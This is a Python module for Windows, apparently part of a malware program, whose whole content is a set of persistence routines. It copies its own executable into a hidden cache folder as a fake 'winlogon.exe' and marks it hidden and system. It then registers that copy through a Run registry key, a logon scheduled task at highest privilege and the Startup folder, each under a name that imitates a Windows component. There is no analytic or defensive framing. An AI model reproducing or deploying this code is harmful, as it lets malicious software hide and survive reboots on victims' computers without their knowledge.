import os
import sys
import shutil
import ctypes
import winreg
from pathlib import Path

RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"

def _self_path() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

def _hidden_target() -> Path:
    base = Path(os.getenv("LOCALAPPDATA", str(Path.home())))
    target_dir = base / "Microsoft" / "Windows" / "Themes" / "Caches"
    target_dir.mkdir(parents=True, exist_ok=True)
    target = target_dir / "winlogon.exe"  # decoy name
    return target

def install_copy() -> Path:
    """copy self to hidden dir + set hidden+system"""
    src = _self_path()
    dst = _hidden_target()
    if src.resolve() != dst.resolve():
        shutil.copy2(src, dst)
    try:
        ctypes.windll.kernel32.SetFileAttributesW(str(dst), 0x02 | 0x04)
    except Exception:
        pass
    return dst

def install_registry(target: Path, name: str = "Windows Logon Helper") -> bool:
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, name, 0, winreg.REG_SZ, str(target))
        return True
    except Exception:
        return False

def install_scheduled_task(target: Path, name: str = "WindowsUpdateTask") -> bool:
    cmd = f'schtasks /Create /TN "{name}" /TR "\"{target}\"" /SC ONLOGON /RL HIGHEST /F'
    return os.system(cmd) == 0

def install_startup_folder(target: Path) -> bool:
    startup = Path(os.getenv("APPDATA", "")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    if not startup.exists():
        return False
    try:
        link = startup / "WindowsSecurity.lnk"
        if not link.exists():
            shutil.copy2(target, startup / target.name)
        return True
    except Exception:
        return False

def install_all() -> dict:
    target = install_copy()
    return {
        "copy": str(target),
        "registry": install_registry(target),
        "task": install_scheduled_task(target),
        "startup": install_startup_folder(target),
    }
